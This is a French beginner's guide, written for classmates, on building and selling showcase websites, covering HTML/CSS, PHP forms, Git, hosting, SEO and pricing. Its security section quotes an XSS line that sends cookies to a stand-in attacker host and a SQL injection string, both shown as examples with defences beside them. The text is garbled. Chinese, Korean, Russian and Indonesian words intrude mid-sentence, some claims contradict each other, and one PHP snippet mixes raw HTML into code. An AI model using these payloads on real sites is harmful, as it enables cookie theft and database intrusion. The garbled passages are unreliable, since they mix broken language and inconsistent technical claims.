# Guide Complet: Créer un Site Web Vitrine et le Vendre 💼

> **⚠️ SÉCURITÉ TRES IMPORTANT - À LIRE ABSOLUMENT ⚠️**
> 
> Si vous Faites des bêtises en sécurité, VOUS POUVEZ AVOIR DE GRAVES PROBLÈMES LEGAUX car c'est un commerce, pas une arnaque!
> Si vous avez le moindre doute: CONTACTEZ-MOI (Snap: [votre-snap]) avant de déployer votre site!

---

## 📋 TABLE DES MATIÈRES

1. [C'est quoi un site vitrine?](#1-cest-quoi-un-site-vitrine)
2. [Les bases: HTML/CSS](#2-les-bases-htmlcss)
3. [Architecture d'un site: Header/Footer/Contenu](#3-architecture-dun-site)
4. [Backend vs Frontend](#4-backend-vs-frontend)
5. [PHP:왜=on-l'utilise](#5-php-pourquoi-on-lutilise)
6. [Git: Le versionnement du code](#6-git-le-versionnement-du-code)
7. [Hébergement: InfinityFree, Infomaniak, Netlify](#7-hébergement)
8. [ SSH, FTP: Comment Mettre son site en ligne](#8-ssh-ftp-mettre-son-site-en-ligne)
9. [L'IA: Quel outil utiliser et quand](#9lia-quel-outil-utiliser-et-quand)
10. [ Sécurité:🚨TRES IMPORTANT🚨](#10sécurité-très-important)
11. [ SEO: Comment être trouvé sur Google](#11-seo-comment-être-trouvé-sur-google)
12. [Prix et tarification](#12-prix-et-tarification)
13. [Exemple de site que j'ai fait](#13-exemple-de-site-que-jai-fait)
14. [Pour aller plus loin](#14-pour-aller-plus-loin)
15. [ Me contacter](#15-me-contacter)

---

## 1. C'EST QUOI UN SITE VITRINE? 🏪

Un **site vitrine** c'est comme une carte de visite digitale. Il a pour but de:
- Présenter une entreprise, un artisan, un service
- Permettre aux clients de contacter le professionnel
- Montrer les services/produits proposés
- Être foundé sur Google (SEO)

> **Ce N'est PAS un site e-commerce** (pour vendre directement en ligne)
> Pour ça, il faut des choses plus compliquées (paiements, Panier, etc.)

### Exemple concret:
- Site pour un plombier: "Voici mes services, mes tarifs, mes photos de réalisations, comment me contacter"
- Site pour un photographe: "Mon portfolio, mes prix, formulaire de contact"
- Site pour un restaurant: "Menu, photos des plats, horaires, Réservation"

**Objectif:** Convertir les visiteurs en clients! 🎯

---

## 2. LES BASES: HTML/CSS 📝

### 2.1 HTML: La Structure

HTML = **HyperText Markup Language**
C'est le squelette de votre page. Voici 15 lignes maximum pour un site simple:

```html
<!DOCTYPE html>
<html lang="fr">
<head>
    <meta charset="UTF-8">
    <title>Mon Super Site</title>
    <link rel="stylesheet" href="style.css">
</head>
<body>
    <!-- Header = En-tête -->
    <header>
        <h1>Mon Entreprise</h1>
        <nav>
            <a href="#accueil">Accueil</a>
            <a href="#services">Services</a>
            <a href="#contact">Contact</a>
        </nav>
    </header>

    <!-- Contenu principal -->
    <main>
        <section id="accueil">
            <h2>Bienvenue!</h2>
            <p>Voici ma super entreprise...</p>
        </section>
        
        <section id="services">
            <h2>Mes Services</h2>
            <p> Service 1, Service 2, Service 3</p>
        </section>
        
        <section id="contact">
            <h2>Me Contacter</h2>
            <p>Email: mon@email.fr</p>
        </section>
    </main>

    <!-- Footer = Pied de page -->
    <footer>
        <p>© 2024 Mon Entreprise - Créé avec ❤️</p>
    </footer>
</body>
</html>
```

**Explications rapides:**
- `<header>` = L'en-tête (logo, menu de navigation)
- `<main>` = Le contenu principal
- `<footer>` = Le pied de page (copyright, liens légaux)
- `<nav>` = La navigation (les liens pour naviguer sur le site)
- `<section>` = Une section de contenu
- `<h1>`, `<h2>` = Les titres (h1 = plus gros, h6 = plus petit)
- `<p>` = Un paragraphe de texte
- `<a>` = Un lien (href = où va le lien)
- `<link rel="stylesheet">` = Comment rattacher le CSS

### 2.2 CSS: Le Style (3 lignes minimum!)

```css
/* style.css - 3 lignes max pour commencer */
body {
    font-family: Arial, sans-serif;
    margin: 0;
    padding: 0;
}

header {
    background: #2c3e50;
    color: white;
    padding: 20px;
}

nav a {
    color: white;
    margin-right: 15px;
    text-decoration: none;
}

section {
    padding: 40px 20px;
}

footer {
    background: #34495e;
    color: white;
    padding: 20px;
    text-align: center;
}
```

**C'est tout simple:**
- `background` = couleur de fond
- `color` = couleur du texte
- `padding` = espace INTÉRIEUR (entre le bord et le contenu)
- `margin` = espace EXTÉRIEUR (entre les éléments)
- `text-decoration: none` =_enlever le soulignement des liens

---

## 3. ARCHITECTURE D'UN SITE 🏗️

### 3.1 HEADER (En-tête)

Le header c'est la PREMIÈRE CHOSE que les gens voient. Il contient:
- Le logo ou le nom de l'entreprise
- Le menu de navigation
- Eventuellement un bouton d'appel à l'action

**Exemple de header HTML:**
```html
<header>
    <div class="logo">
        <img src="logo.png" alt="Mon Logo">
    </div>
    <nav>
        <a href="index.html">Accueil</a>
        <a href="services.html">Services</a>
        <a href="realisations.html">Réalisations</a>
        <a href="contact.html">Contact</a>
    </nav>
</header>
```

### 3.2 FOOTER (Pied de page)

Le footer c'est la DERNIÈRE CHOSE. Obligatoirement:
- Copyright © 2024 [Nom entreprise]
- Mentions légales (obligatoire!)
- Politique de confidentialité (obligatoire si collecte de données)
- Liens vers les réseaux sociaux

**Exemple:**
```html
<footer>
    <div class="mentions-legales">
        <a href="mentions-legales.html">Mentions légales</a>
    </div>
    <div class="reseaux-sociaux">
        <a href="https://instagram.com/moncompte">Instagram</a>
    </div>
    <p>© 2024 Mon Entreprise - Tous droits réservés</p>
</footer>
```

### 3.3 CONTENU PRINCIPAL (Main)

C'est là où vous mettez:
- La présentation
- Les services
- Le portfolio/les réalisations
- Les témoignages clients
- Le formulaire de contact

> **⚠️ IMPORTANT: Chaque page a UN SEUL H1 (titre principal)! ⚠️**
> Google n'aime pas les sites avec plusieurs H1

---

## 4. BACKEND VS FRONTEND ⚙️

### 4.1 FRONTEND (Ce qu'on VOIT)

Le frontend c'est la Partie VISIBLE du site:
- HTML (structure)
- CSS (style)
- JavaScript (interactivité)
- Images, vidéos

**C'est comme la façade d'un magasin:**

```
┌─────────────────────────────────┐
│           FRONTEND               │
│   ┌───┐ ┌───┐ ┌───┐ ┌───┐      │
│   │   │ │   │ │   │ │   │      │
│   └───┘ └───┘ └───┘ └───┘      │
│   HTML  CSS  JS  Images         │
└─────────────────────────────────┘
```

### 4.2 BACKEND (Ce qu'on NE VOIT PAS)

Le backend c'est la partie INVISIBLE mais Indispensable:
- Serveur (où le site est hébergé)
- Base de données (où on stocke les infos)
- PHP (le langage qui traite les données)
- API (les ponts entre les systèmes)

**C'est comme l'arrière-boutique:**

```
┌─────────────────────────────────┐
│           BACKEND                │
│   ┌─────────────────────────┐   │
│   │   Serveur + Base de      │   │
│   │   Données + PHP         │   │
│   └─────────────────────────┘   │
└─────────────────────────────────┘
```

### 4.3 Exemple concret:

**Tu vas sur un site de restaurant et tu remplis un formulaire de contact:**

1. **Frontend:** Tu vois le formulaire, tu memasukkan ton nom, email, message
2. **Backend:** Quand tu appuies sur "Envoyer", PHP traite le formulaire
3. **Backend:** Le serveur envoi un email au restaurant
4. **Frontend:** Tu vois le message "Merci pour votre message!"

```
Visiteur → [Formulaire HTML] → [PHP Traitement] → [Email] → Restaurateur
           FRONTEND              BACKEND
```

---

## 5. PHP: POURQUOI ON L'UTILISE 🐘

### 5.1 C'est quoi PHP?

**PHP** = "PHP: Hypertext Preprocessor"
C'est un langage de programmation QUI TOURNE SUR LE SERVEUR (pas dans le navigateur)

**Avantages:**
- ✅ Gratuit et open source
- ✅ Fonctionne超级 bien avec les bases de données
- ✅ Facile à apprendre (pour commencer)
- ✅ Presque TOUS les hébergeurs le Supportent
- ✅ Parfait pour les sites vitrines

**Inconvénients:**
- ❌ Le code source est visible sur le serveur (donc attention aux secrets!)
- ❌ Pas le plus performant pour les très gros sites
- ❌ Peut être vulnérable si mal codé

### 5.2 Exemple PHP simple: Formulaire de contact

**contact.php:**
```php
<?php
// Vérifier si le formulaire est soumis
if ($_SERVER["REQUEST_METHOD"] == "POST") {
    // Récupérer les données
    $nom = htmlspecialchars($_POST["nom"]);
    $email = htmlspecialchars($_POST["email"]);
    $message = htmlspecialchars($_POST["message"]);
    
    // Valider l'email
    if (filter_var($email, FILTER_VALIDATE_EMAIL)) {
        // Envoyer l'email (ici juste une simulation)
        echo "Merci $nom! Votre message a été envoyé.";
    } else {
        echo "Erreur: Email invalide.";
    }
}
?>

<!-- Formulaire HTML -->
<form method="POST" action="contact.php">
    <input type="text" name="nom" placeholder="Votre nom" required>
    <input type="email" name="email" placeholder="Votre email" required>
    <textarea name="message" placeholder="Votre message" required></textarea>
    <button type="submit">Envoyer</button>
</form>
```

**⚠️ TRES IMPORTANT - La sécurité:**
- `htmlspecialchars()` = Empêche les attaques XSS (injection de code malveillant)
- `filter_var($email, FILTER_VALIDATE_EMAIL)` = Vérifie que l'email est valide
- NEVER faire confiance aux données utilisateur DIRECTEMENT!

### 5.3 Où placer les fichiers PHP?

```
mon-site/
├── index.php          (page d'accueil)
├── contact.php        (formulaire de contact)
├── includes/
│   ├── header.php    (en-tête commun)
│   └── footer.php    (pied de page commun)
├── css/
│   └── style.css
└── images/
    └── logo.png
```

---

## 6. GIT: LE VERSIONNEMENT DU CODE 📦

### 6.1 C'est quoi Git?

**Git** c'est un système qui:
- Sauvegardechaque modification de votre code
- Permet de revenir en arrière si quelque chose ne fonctionne pas
- Permet de travailler à plusieurs sur le même projet
- Est LA NORME dans l'industrie du développement

> **Sans Git, tu ne es Pas un développeur professionnel!**

### 6.2 Les commandes essentielles

```bash
# INITIALISER un nouveau projet
git init

# AJOUTER tous les fichiers
git add .

# FAIRE un "snapshot" (commit)
git commit -m "Mon premier commit"

# VOIR le statut
git status

# VOIR l'historique
git log

# CRÉER une branche (pour tester des choses sans casser le principal)
git branch ma-branche

# CHANGER de branche
git checkout ma-branche

# FUSIONNER des branches
git merge ma-branche
```

### 6.3 GitHub/GitLab: Le cloud pour ton code

**GitHub** = C'est comme Google Drive mais pour le code

```
┌─────────────────────────────────────────────────┐
│                 MON DEPOT                     │
│  ┌─────────────────────────────────────────┐  │
│  │  Projet Site Web Vitrine                 │  │
│  │                                         │  │
│  │  📁 index.html                         │  │
│  │  📁 style.css                          │  │
│  │  📁 contact.php                        │  │
│  │                                         │  │
│  │  Commits:                                │  │
│  │  - commit 3: Correction bug contact   │  │
│  │  - commit 2: Ajout CSS                  │  │
│  │  - commit 1: Structure initiale        │  │
│  └─────────────────────────────────────────┘  │
└─────────────────────────────────────────────────┘
```

### 6.4 Comment créer un repo GitHub:

1. Va sur **github.com**
2. Clique **"New repository"**
3. Donne un nom (ex: "mon-site-vitrine")
4. Choisis **Public** ou **Private**
5. Clique **"Create repository"**
6. Suis les instructions pour pousser ton code

**En local:**
```bash
cd mon-site
git init
git add .
git commit -m "Premier commit"
git branch -M main
git remote add origin https://github.com/ton-pseudo/ton-repo.git
git push -u origin main
```

### 6.5 POURQUOI c'est IMPORTANT pour vous:

1. **Sécurité:** Si vous cassz votre site, vous pouvez revenir en arrière
2. **Professionnalisme:** Les clients adorent voir que vous utilisez Git
3. **Travail d'équipe:** Si vous bossez à plusieurs, chacun peut travailler sur sa branche
4. **Portfolio:** Vous pouvez montrer votre code sur GitHub!

---

## 7. HÉBERGEMENT: INFINITYFREE, INFOMANIAK, NETLIFY 🌐

### 7.1 Tableau comparatif:

| Hébergeur | Prix | PHP | Base de données | Domaine gratuit | DDOS |
|-----------|------|-----|-----------------|-------------------|-----|
| **InfinityFree** | Gratuit ✅ | ✅ | ✅ MySQL | ✅ .epizy.com | ❌ |
| **Infomaniak** | ~5€/mois ✅ | ✅ | ✅ | ✅ .infomaniak.com | ✅ |
| **Netlify** | Gratuit ✅ | ❌ | ❌ | ✅ .netlify.app | ✅ |
| **OVH** | ~5€/mois ✅ | ✅ | ✅ | ❌ | ✅ |

### 7.2 InfinityFree (Recommandé pour DÉBUTER)

**AVANTAGES:**
- ✅ 100% Gratuit
- ✅ PHP + MySQL inclus
- ✅ Nom de domaine gratuit (.epizy.com)
- ✅ Pas de publicité

**INCONVÉNIENTS:**
- ❌ Serveurs parfois lents
- ❌ Pas de support officiel
- ❌ Publicité imposée parfois
- ❌ Pas de SSL automatique (http au lieu de https)

**Comment l'utiliser:**
1. Va sur **infinityfree.net**
2. Crée un compte gratuit
3. Crée un "website"
4. Upload tes fichiers via le FileManager ou FTP

### 7.3 Infomaniak (Recommandé pour PROJETS SÉRIEUX)

**AVANTAGES:**
- ✅ Serveurs très rapides (Suisse!)
- ✅ Support excellent
- ✅ PHP 8.x moderne
- ✅ SSL gratuit (https)
- ✅ Nominis (domaine .fr gratuit pendant 1 an)
- ✅ RGPD compliant (données en Suisse)

**INCONVÉNIENTS:**
- ❌ Payants (~5€/mois)
- ❌ Pas de gratuite

**Prix:**
- Starter: ~5€/mois
- Performance: ~10€/mois

### 7.4 Netlify (Pour les sites STATIQUES)

**AVANTAGES:**
- ✅ 100% Gratuit
- ✅ Déploiement automatique depuis GitHub
- ✅ SSL gratuit
- ✅ Très rapide (CDN global)
- ✅ Fonctions serverless

**INCONVÉNIENTS:**
- ❌ **PAS DE PHP!** (donc pas de formulaire dynamique)
- ❌ Pas de base de données MySQL

**Attention:** Netlify = seulement HTML/CSS/JS. Pas de PHP!

### 7.5 Mon conseils:

| Ton niveau | Hébergeur recommandé |
|-----------|---------------------|
| Débutant complet | **InfinityFree** (gratuit,'apprends) |
| Projet sérieux premier client | **Infomaniak** (~5€/mois) |
| Site statique (HTML only) | **Netlify** (gratuit, rapide) |

---

## 8. SSH, FTP: COMMENT METTRE SON SITE EN LIGNE 📤

### 8.1 FTP (File Transfer Protocol)

**C'est la méthode LA + SIMPLE pour les débutants:**

```
┌─────────────────────────────────────────┐
│            TON ORDINATEUR               │
│   ┌─────────────────────────────────┐  │
│   │  index.html  → UPLOAD → Serveur  │  │
│   │  style.css    → UPLOAD → Serveur  │  │
│   │  contact.php → UPLOAD → Serveur  │  │
│   └─────────────────────────────────┘  │
└─────────────────────────────────────────┘
```

**Comment faire avec FileZilla:**

1. Télécharge **FileZilla** (gratuit)
2. Ouvre le software
3. Entre les identifiants (fournis par l'hébergeur):
   - Hôte: ftp.monsite.com
   - Identifiant: ton-email
   - Mot de passe: ton-mdp
   - Port: 21
4. Glisse-dépose tes fichiers dans `/htdocs` ou `/public_html`

### 8.2 SSH (Secure Shell)

**SSH** c'est pour se connecter au serveur DIRECTEMENT et exécuter des commandes:

```
┌─────────────────────────────────────────┐
│            TERMINAL (Mac/Linux)         │
│   ┌─────────────────────────────────┐  │
│   │  $ ssh user@monserveur.com        │  │
│   │  > cd /var/www/html             │  │
│   │  > ls                           │  │
│   │  index.html  style.css         │  │
│   │  > git pull origin main        │  │
│   └─────────────────────────────────┘  │
└─────────────────────────────────────────┘
```

**Commandes SSH utiles:**

```bash
# Se connecter
ssh utilisateur@serveur.com

# Naviguer dans les dossiers
cd /var/www/html
ls -la

# Voir les erreurs PHP
tail -f /var/log/apache2/error.log

# Redémarrer un service
sudo systemctl restart php8.1-fpm
```

**⚠️ SECURITY VERY IMPORTANT:**
- Ne JAMAIS donner ton mot de passe SSH à quelqu'un!
- Utilise des clés SSH (plus sûr que les mots de passe)
- Si tu dois donner un accès: crée un utilisateur spécial avec PEU de droits

---

## 9. L'IA: QUEL OUTIL UTILISER ET QUAND 🤖

### 9.1 Tableau comparatif:

| IA | Usage principal | Prix | RGPD | Langue |
|----|---------------|------|-----|-------|
| **ChatGPT** | Tout faire (code, texte, idées) | Freemium | ❌ Données US | Français ✅ |
| **Gemini (Google)** | Recherche + Code | Gratuit | ❌ Données US | Français ✅ |
| **Mistral (Le Chat)** | Code + Français | Gratuit | ✅ Données FR | Français ✅ |
| **Claude (Anthropic)** | Code + Analyse | Freemium | ❌ Données US | Français ✅ |

### 9.2 Quand utiliser QUOI:

**Pour GÉNÉRER DU CODE:**
✅ **Mistral (Le Chat)** - français, RGPD, gratuit
✅ **ChatGPT** - très bon code, mais données aux US
✅ **Claude** - excellent pour le code propre

**Pour RÉDIGGER DU TEXTE (présentation, articles):**
✅ **ChatGPT** - bon pour generates du texte
✅ **Mistral** - good pour du contenu en français
✅ **Gemini** - интегрирован с Google pour поиск

**Pour CRÉER DES IDÉES:**
✅ **ChatGPT** - parfait pourbrainstormer
✅ **Tous les autres** - fonctionnent bien

### 9.3 Comment UTILISER l'IA CORRECTEMENT:

**MAUVAIS EXEMPLE:**
```
"Créer un site web"
```

→ L'IA ne sait pas ce que tu veux. Résultat: code nul.

**BON EXEMPLE:**
```
"Je veux créer un site vitrine pour un plombier.
Il doit avoir:
- Une page d'accueil avec présentation
- Une page services (dépannage, installation, entretiens)
- Une page contact avec formulaire PHP
- Design professionnel, couleurs bleu/blanc
- Code en PHP avec structure MVC svp"

→ L'IA comprend exactement ce que tu veux!
```

> **Plus tu es PRÉCIS, meilleur est le résultat!**

### 9.4 Intégrer l'IA dans ton site:

**Option 1: Via l'API Mistral (RECOMMANDÉ pour RGPD)**

```php
<?php
// Mistral API - Données stay en France (RGPD compliant!)

// 1. Obtenir une clé API sur mistral.ai
$api_key = "ton_api_key_mistral";

// 2. Préparer la requête
$ch = curl_init('https://api.mistral.ai/v1/chat/completions');
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode([
    'model' => 'mistral-small-latest',
    'messages' => [
        ['role' => 'user', 'content' => 'Explique-moi comment réparer un robinets qui fuit']
    ]
]));
curl_setopt($ch, CURLOPT_HTTPHEADER, [
    'Authorization: Bearer ' . $api_key,
    'Content-Type: application/json'
]);

// 3. Récupérer la réponse
$response = curl_exec($ch);
$data = json_decode($response, true);
echo $data['choices'][0]['message']['content'];
?>
```

**⚠️ SÉCURITÉ - TRES IMPORTANT:**
- Ne JAMAIS exposer ta clé API publiquement!
- Utilise des variables d'environnement pour stocker les clés
- Pour un site commercial: utilise Mistral (données en France)

### 9.5 Comment rester À JOUR:

**Abonnez-vous à:**
- 📺 **TikTok**: @devtheory, @coding_ads, @lesdevelopers
- 📺 **YouTube**: Grafikart, Les Teachers du Net
- 📱 **LinkedIn**: Suivez des devs pédagogues
- 📧 **Newsletters**: Dev.to, CSS-Tricks

---

## 10. SÉCURITÉ: 🚨TRES IMPORTANT🚨 🛡️

> **⚠️ ALERTE CRITIQUE - À LIRE ABSOLUMENT !** ⚠️
>
> Si vous faites des ERREURS DE SÉCURITÉ sur un site commercial :
> - Vous pouvez avoir des PROCÈS
> - Vous pouvez avoir des AMENDES (jusqu'à 4 % du CA mondial !)
> - Votre CLIENT peut avoir des PROBLÈMES avec la CNIL
> - Vous pouvez être RESPONSABLE PÉNALEMENT
>
> **SI TU AS UN DOUTE : CONTACTEZ-MOI !**

### 10.1 Les PRINCIPAUX RISQUES:

#### 🔴 XSS (Cross-Site Scripting)
**C'est quand un pirate injecte du JavaScript malveillant dans ton site:**

```html
<!--输入: -->
<script>document.location='https://pirate.com?cookie='+document.cookie</script>

<!-- Ce script vole les cookies des visiteurs! -->
```

**COMMENT SE PROTÉGER:**
```php
// TOUJOURS utiliser htmlspecialchars() pour afficher des données utilisateur
echo htmlspecialchars($donnee_utilisateur, ENT_QUOTES, 'UTF-8');
```

#### 🔴 Injection SQL
**C'est quand un pirate injecte du SQL pour voler ta base de données:**

```sql
--输入不良:
' OR '1'='1

--Cela peut contourner l'authentification! -->
```

**COMMENT SE PROTÉGER:**
```php
// Utiliser des REQUÊTES PARAMÉTRISÉES (prepared statements)
$stmt = $pdo->prepare("SELECT * FROM users WHERE email = :email");
$stmt->execute(['email' => $email]);
$user = $stmt->fetch();
```

#### 🔴CSRF (Cross-Site Request Forgery)
**C'est quand un pirate soumet un formulaire à votre insu:**

**COMMENT SE PROTÉGER:**
```php
// Générer un token anti-CSRF
session_start();
if (empty($_SESSION['csrf_token'])) {
    $_SESSION['csrf_token'] = bin2hex(random_bytes(32));
}

// Dans ton formulaire:
<input type="hidden" name="csrf_token" value="<?php echo $_SESSION['csrf_token']; ?>">

// Lors de la soumission:
if (!hash_equals($_SESSION['csrf_token'], $_POST['csrf_token'])) {
    die("Erreur de sécurité!");
}
```

#### 🔴 Mots de passe FAIBLES
**Mots de passe常见:"123456", "password", "admin"**

**COMMENT SE PROTÉGER:**
- Utiliser password_hash() et password_verify()
- Forcer des mots de passe complexes
- Utiliser 2FA (double authentification)

```php
// Hasher un mot de passe
$hash = password_hash($mot_de_passe, PASSWORD_DEFAULT);

// Vérifier un mot de passe
if (password_verify($mot_de_passe, $hash)) {
    // Connexion réussie!
}
```

### 10.2 Checklist sécurité OBLIGATOIRE:

| Action | Priorité |
|--------|----------|
| Utiliser HTTPS (SSL) | 🚨 CRITICAL |
| htmlspecialchars() sur toutes les données utilisateur | 🚨 CRITICAL |
| Requêtes paramétrisées (PDO) | 🚨 CRITICAL |
| Mots de passe hashés | 🚨 CRITICAL |
| Tokens CSRF | ⚠️ HAUTE |
| Validation des formulaires | ⚠️ HAUTE |
| Mettre à jour PHP régulièrement | ⚠️ HAUTE |
| Sauvegarder souvent | ⚠️ MOYENNE |
| Logs d'erreurs | 📋 BASIC |

### 10.3 Ce qui peut arriver si vous ne faites PAS attention:

```
┌─────────────────────────────────────────────────┐
│         SCÉNARIO: TU NE FAIS PAS ATTENTION        │
├─────────────────────────────────────────────────┤
│                                                 │
│ 1. Pirate injecte du code sur ton site         │
│ 2. Il vole les données clients                │
│ 3. Il redire ton domaine vers son site       │
│ 4. Tes clients se font avoir                  │
│ 5. Tu as un PROCÈS                           │
│ 6. Tu payes une AMENDE (hasta 4% du CA!)        │
│ 7. Ton client te poursuivre                  │
│ 8. Tu as une mention au CASIER                 │
│                                                 │
└─────────────────────────────────────────────────┘
```

> **⚠️ DONC: SI TU AS UN DOUTE, CONTACTEZ-MOI! C'est mieux de demander que de regretter!**

---

## 11. SEO: COMMENT ÊTRE TROUVÉ SUR GOOGLE 🔍

### 11.1 C'est quoi le SEO?

**SEO** = Search Engine Optimization
C'est l'art d'être BIEN PLACÉ sur Google quand quelqu'un cherche tes Services

**Plus tu es bien placé, plus tu as de clients!**

```
Recherche Google: "plombier paris"
    │
    ▼
┌────────────────────────────────────┐
│ 1.Site A (publicité)              │ ← Tu paies pour être ici
│ 2. Site B (SEO meilleur)          │ ← C'est là qu'on veut être!
│ 3. Site C (SEO moyen)             │
│ 4. Site D (pas de SEO)           │ ← Personne ne voit
└────────────────────────────────────┘
```

### 11.2 Les points clés du SEO:

#### 1. Le TITRE de la page (标题)
```html
<title>Mon Entreprise - Services de Plomberie à Paris</title>
```
→ Doit contenir le mot-clé principal!

#### 2. La MÉTA description (描述)
```html
<meta name="description" content="Spécialiste en plomberie à Paris.
Dépannage rapide, devis gratuit. Appelez-nous!">
```
→ C'est ce qui s'affiche dans Google

#### 3. Les HEADERS (标题标签)
```html
<h1>Plombier Professionnel à Paris</h1>
<h2>Mes Services</h2>
<h2>Dépannage Urgent</h2>
```

#### 4. Le contenu TEXTUEL
→Google Lit le texte pour comprendre ta page
→ Écris DU VRAI contenu (pas que des images!)

#### 5. Les Images optimisées
```html
<img src="plombier-paris.jpg" alt="Plombier professionnel à Paris" title="Mon plombier">
```
→ L'attribut **alt** est Obligatoire!

#### 6. Les liens internes
```html
<a href="/services.html">Mes Services</a>
<a href="/contact.html">Me Contacter</a>
```

### 11.3 Checker son SEO:

- **Google Search Console** (gratuit): Voir comment Google voit ton site
- **PageSpeed Insights** (gratuit): Vitesse du site
- **Schema.org**: Datos structurées pour Google

---

## 12. PRIX ET TARIFICATION 💰

### 12.1 Comment calculer tes prix:

| Élément | Prix indicatifs |
|--------|----------------|
| Site vitrine simple (5-10 pages) | 300€ - 800€ |
| Site vitrine avec CMS | 500€ - 1500€ |
| Site vitrine avec fonctionnalités avancées | 1000€ - 3000€ |
| Maintenance mensuelle | 50€ - 200€/mois |
| Hébergement + Domaine | 5€ - 15€/mois |

### 12.2 Estimer son temps:

```
Site simple: ~10-20 heures
    │
    ├── Analyse besoin client: 2h
    ├── Rédaction contenu: 4h
    ├── Intégration HTML/CSS: 6h
    ├── PHP/Formulaires: 4h
    ├── Tests: 2h
    └── Révisions: 2h
```

**Si tu débutes:**
- Compte 20€/heure au début
- Plus tu fais, plus tu vas vite
- Eventually, vise 50-80€/heure

### 12.3 Ce qui est INCLUS dans un site professionnel:

- ✅ Structure HTML propre
- ✅ Design responsive (marche sur mobile)
- ✅ Formulaire de contact fonctionnel
- ✅ Optimisation SEO de base
- ✅ Mentions légales
- ✅ HTTPS (SSL)
- ✅ Tests sur plusieurs navigateurs
- ✅ Documentation d'utilisation

### 12.4 Ce QUI change d'une vraie AGENCE:

| То | Agence | Toi (débutant) |
|---|--------|-------------|
| Prix | 2000€ - 10000€ | 300€ - 1000€ |
| Délai | 2-6 mois | 1-4 semaines |
| Support | Pro | Email/Téléphone |
| Maintenance | Inclus | En plus |
| Packaging | Clef en main | Simplifié |

**Avantage concurrentiel:**
- Tu Es plus rapide, moins cher
- Tu es plus proche du client
- Tu peux proposer du Sur-Mesure

> **⚠️ IMPORTANT: Si tu n'espas déclaré, tu ne peux PAS vendre au même prix qu'une vraie agence!**
> - Déclare tes revenus (micro-BIC ou portage)
> - Sinon: tu exposes à des problemes avec le fisc

---

## 13. EXAMPLE DE SITE QUE J'AI FAIT 📸

### 13.1 Instant Photo Studio (vitrine.instant-photo-studio.fr)

Voici un example de site que j'ai fait:

**Structure:**
- Page d'accueil avec Hero (grande image d'intro)
- Section "À propos"
- Section "Services" (plusieurs types de séances)
- Section "Galerie photos"
- Section "Avis clients"
- Formulaire de contact PHP
- Footer avec mentions légales

**lien:** https://vitrine.instant-photo-studio.fr

### 13.2 Un autre example (maquette)

lien: https://maquette1.instant-photo-studio.fr

### 13.3 Ce que tu peux voir sur ces sites:

- Structure propre (header > main > footer)
- Design moderne et professionnel
- Formulaire PHP fonctionnel
- Images optimisées
- Responsive (mobile OK)
- HTTPS fonctionnel

> **Allez les regarder pour comprendre la structure d'un BON site vitrine!**

---

## 14. POUR ALLER PLUS LOIN 🚀

### 14.1 Langages/technos à apprendre par la suite:

| Niveau | Technologie | À quoi ça sert |
|--------|-----------|--------------|
| ★☆☆ | HTML/CSS | Base du web |
| ★☆☆ | PHP | Backend simple |
| ★★☆ | JavaScript | Interactivité |
| ★★☆ | MySQL | Base de données |
| ★★★ | React/Vue | Frontend moderne |
| ★★★ | Node.js | Backend moderne |
| ★★★ | WordPress | CMS prêt à utiliser |

### 14.2 Ressources gratuites:

**Pour apprendre:**
- **W3Schools** (w3schools.com) - Cours interactifs
- **MDN Web Docs** (developer.mozilla.org) - Référence officielle
- **Grafikart** (youtube) - Tutos français
- **OpenClassrooms** - Cours gratuits

**Pour s'inspirer:**
- **Awwwards** (awwwards.com) - Les plus beaux sites
- **Dribbble** (dribbble.com) - Design inspiration
- **Pinterest** - Idées graphiques

### 14.3 Communauté:

Rejoignez:
- **Discord**: Les Developers (parlé français)
- **Reddit**: r/webdev, r/frenchwebdev
- **Facebook Groups**: Dev Web Français

---

## 15. ME CONTACTER 📱

> **⚠️ C'EST TRES IMPORTANT! ⚠️**
> 
> Si tu as LE MOINDRE DOUTE sur quelque chose:
> - LA SÉCURITÉ
> - UN CODE QUE TU NE COMPRENDS PAS
> - UN CLIENT QUI DEMANDE DES CHOSES LÉGALES
> - COMMENT PRIX TON TRAVAIL
> - n'importe quoi d'autre!
> 
> **CONTACTEZ-MOI! Je prefervous aider que vous voir faire des betises!**

### Comment me joindd

- **Snapchat**: [TON-SNAP]
- **Instagram**: [TON-INSTA]
- **Email**: [TON-EMAIL]
- **WhatsApp/Téléphone**: [TON-NUMERO]

### Ce que je propose:

✅ **Aide gratuite** - Posez-moi vos questions, je répondrai!
✅ **Formation gratuite** - Je peux vous former si vous êtes motivés!
✅ **Collaboration** - Si vous bossez bien, vous pouvez travailler sur mes Projets!
✅ **Conseil** - Avant de signer avec un client, CONSULTEZ-MOI!

> **Un client mécontent = PROBLEME**
> **Un client content = RECOMMANDATION = PLUS DE CLIENTS**

---

## 📝 RÉSUMÉ (TL;DR)

✓ **Site vitrine** = carte de visite digitale
✓ **HTML/CSS** = structure et style (15 lignes + 3 lignes doable!)
✓ **PHP** = pour les formulaires dynamiques
✓ **Git** = Obligatoire pour versionner son CODE
✓ **Hébergement**: InfinityFree (gratuit) ou Infomaniak (payant mais pro)
✓ **FTP** = pour uploader tes fichiers
✓ **IA**: Mistral (RGPD, gratuit) pour coder en français
✓ **SÉCURITÉ**: 🚨TOUJOURS Utiliser htmlspecialchars() + requêtes préparées!
✓ **SEO**: Titre + meta description + contenu texte
✓ **Prix**: 300-1000€ pour un site Simple
✓ **SI DOUTE**: CONTACTEZ-MOI!

---

> **⚠️ DERNIÈRE ALERTE ⚠️**
> 
> La sécurité n'est pas une option. C'est OBLIGATOIRE.
> Si tu deploy un site commercial sans precautions:
> - Tu risques des PROCÈS
> - Tu risques des AMENDES
> - Ton CLIENT risque des problemes
> 
> **SOIS RESPONSABLE, FAIS BIEN LES CHOSES!**
> 
> Et si tu as besoin d'aide: **CONTACTEZ-MOI!**
> 
> 🎯 On готов à bosser ENSEMBLE si vous êtes motivés!
> 
> **Allez, on se lance! 🚀**

---

*Document créé pour aider les camarades de classe à démarrer dans le développement web!*
*Last updated: Mai 2026*